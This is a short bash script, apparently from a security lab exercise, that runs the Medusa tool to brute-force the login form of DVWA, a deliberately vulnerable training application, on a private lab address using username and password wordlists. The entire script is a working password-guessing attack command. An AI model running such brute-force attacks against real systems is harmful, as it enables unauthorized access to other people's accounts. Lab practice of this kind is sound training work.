#!/bin/bash

medusa -h 192.168.56.101 -U users.txt -P password.txt -M web-form -t 6 \
  -m FORM:"/dvwa/vulnerabilities/brute/index.php" \
  -m FORM-DATA:"GET?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m CUSTOM-HEADER:"Cookie: PHPSESSID=<valor>; security=high"